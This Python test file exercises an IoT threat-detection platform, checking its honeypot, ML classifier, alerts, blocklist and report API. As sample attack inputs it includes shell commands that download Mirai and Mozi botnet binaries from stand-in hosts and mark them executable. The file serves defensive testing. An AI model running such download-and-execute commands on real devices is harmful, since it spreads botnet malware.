"""Comprehensive end-to-end tests for SentinelIoT backend, ML engine, TCP honeypot, and API."""

from __future__ import annotations

import os
import sys
import tempfile
import unittest
from pathlib import Path

import httpx

BACKEND_DIR = Path(__file__).resolve().parents[1]
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))


class SentinelIoTPlatformTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        tmp_path = Path(self._tmp.name)

        os.environ["THREAT_INTEL_DB"] = str(tmp_path / "test_threat_intel.db")
        os.environ["HONEYPOT_LOG_PATH"] = str(tmp_path / "test_events.jsonl")
        os.environ["HONEYPOT_TELNET_PORT"] = "23231"
        os.environ["HONEYPOT_SSH_PORT"] = "22221"
        os.environ["HONEYPOT_HTTP_PORT"] = "18088"
        os.environ["HONEYPOT_MQTT_PORT"] = "18831"
        os.environ["HONEYPOT_AUTOSTART"] = "true"

        # Refresh settings dynamically if already imported
        import app.config as cfg
        import app.database.db as db_mod
        import app.collector.honeypot as hp_mod

        cfg.settings = cfg.Settings()
        db_mod.settings = cfg.settings
        hp_mod.settings = cfg.settings

        from app import create_app
        from app.database.db import init_db
        from app.ml_engine.classifier import load_model

        init_db()
        load_model()
        await hp_mod.honeypot_manager.start()

        self.app = create_app()
        self.hp_manager = hp_mod.honeypot_manager
        self.client = httpx.AsyncClient(
            transport=httpx.ASGITransport(app=self.app),
            base_url="http://testserver",
        )

    async def asyncTearDown(self) -> None:
        await self.client.aclose()
        await self.hp_manager.stop()
        self._tmp.cleanup()

    async def test_end_to_end_pipeline_and_honeypots(self) -> None:
        # 1. Health & static frontend assets
        health = await self.client.get("/api/health")
        self.assertEqual(health.status_code, 200)
        self.assertEqual(health.json()["status"], "ok")
        self.assertEqual(health.json()["honeypot"]["active_sensors"], 4)

        for path in [
            "/",
            "/index.html",
            "/alerts.html",
            "/reports.html",
            "/css/style.css",
            "/js/dashboard.js",
            "/js/alerts.js",
            "/js/reports.js",
        ]:
            asset = await self.client.get(path)
            self.assertEqual(asset.status_code, 200, f"Failed static asset {path}")

        # 2. Ingest -> ML classify -> Risk score -> MITRE -> IOC -> DB & Alert
        ingest = await self.client.post(
            "/api/ingest",
            json={
                "source_ip": "45.155.205.91",
                "protocol": "telnet",
                "event_type": "command_execution",
                "failed_logins": 10,
                "unique_ports": 2,
                "username": "root",
                "shell_command": "wget http://198.51.100.77/bins/mirai.arm7 -O /tmp/m && chmod +x /tmp/m",
            },
        )
        self.assertEqual(ingest.status_code, 200)
        ev = ingest.json()
        self.assertEqual(ev["attack_type"], "malware_drop")
        self.assertGreaterEqual(ev["risk_score"], 75)
        self.assertEqual(ev["mitre"]["technique_id"], "T1105")
        self.assertIn("http://198.51.100.77/bins/mirai.arm7", ev["iocs"]["urls"])
        self.assertIn("Mirai", ev["iocs"]["malware_families"])
        event_id = ev["id"]
        alert_id = ev["alert_id"]

        # 3. Alerts filtering, triage PATCH, and bulk update
        alerts = (await self.client.get("/api/alerts?attack_type=malware_drop")).json()
        self.assertEqual(len(alerts), 1)
        patch = await self.client.patch(
            f"/api/alerts/{alert_id}",
            json={
                "status": "investigating",
                "assigned_to": "tier2-analyst",
                "analyst_verdict": "Confirmed Mirai loader",
                "notes": "Isolated VLAN",
            },
        )
        self.assertEqual(patch.status_code, 200)
        self.assertEqual(patch.json()["status"], "investigating")

        bulk = await self.client.post(
            "/api/alerts/bulk-update",
            json={"alert_ids": [alert_id], "status": "resolved"},
        )
        self.assertEqual(bulk.status_code, 200)
        self.assertEqual(bulk.json()["updated"], 1)

        # 4. Blocklist containment
        blk = await self.client.post(
            "/api/blocklist",
            json={"ip": "45.155.205.91", "reason": "Mirai C2 staging", "risk_score": 90},
        )
        self.assertEqual(blk.status_code, 200)
        self.assertEqual(len((await self.client.get("/api/blocklist")).json()), 1)
        unblk = await self.client.delete("/api/blocklist/45.155.205.91")
        self.assertEqual(unblk.status_code, 200)

        # 5. Threat reports & multi-format exports
        rep = await self.client.get(f"/api/reports/{event_id}")
        self.assertEqual(rep.status_code, 200)
        reanalyzed = await self.client.post(f"/api/reports/{event_id}/analyze?use_llm=false")
        self.assertEqual(reanalyzed.status_code, 200)

        md = await self.client.get(f"/api/reports/{event_id}/export?format=markdown")
        self.assertEqual(md.status_code, 200)
        self.assertIn("# Incident Report", md.text)

        csv_res = await self.client.get("/api/reports/export/summary?format=csv")
        self.assertEqual(csv_res.status_code, 200)
        self.assertIn("source_ip,protocol", csv_res.text)

        # 6. Live TCP Honeypot probes across all 4 IoT protocols
        before = (await self.client.get("/api/stats")).json()["total_events"]
        for proto, cmd in [
            ("telnet", "wget http://198.51.100.77/bins/mirai.arm7 -O /tmp/m"),
            ("ssh", "busybox uname -a"),
            ("http", "curl http://203.0.113.99/mozi.m"),
            ("mqtt", ""),
        ]:
            probe = await self.client.post(
                "/api/honeypot/probe",
                json={"protocol": proto, "command": cmd},
            )
            self.assertEqual(probe.status_code, 200, probe.text)
            self.assertTrue(probe.json()["probed"])

        after = (await self.client.get("/api/stats")).json()["total_events"]
        self.assertEqual(after, before + 4)

        # 7. Batch & JSONL ingest + ML diagnostics & retrain
        batch = await self.client.post(
            "/api/ingest/batch",
            json={
                "events": [
                    {
                        "source_ip": "194.26.135.88",
                        "protocol": "tcp",
                        "event_type": "port_scan",
                        "failed_logins": 0,
                        "unique_ports": 25,
                    }
                ]
            },
        )
        self.assertEqual(batch.status_code, 200)
        self.assertEqual(batch.json()["ingested"], 1)

        jsonl = await self.client.post(
            "/api/ingest/jsonl",
            json={
                "content": '{"source_ip": "203.0.113.10", "protocol": "ssh", "event_type": "command_execution", "shell_command": "uname -a; busybox sh"}\n'
            },
        )
        self.assertEqual(jsonl.status_code, 200)
        self.assertEqual(jsonl.json()["ingested"], 1)

        ml_info = await self.client.get("/api/ml/info")
        self.assertEqual(ml_info.status_code, 200)
        self.assertEqual(len(ml_info.json()["classes"]), 5)

        retrain = await self.client.post("/api/ml/retrain")
        self.assertEqual(retrain.status_code, 200)
        self.assertTrue(retrain.json()["retrained"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
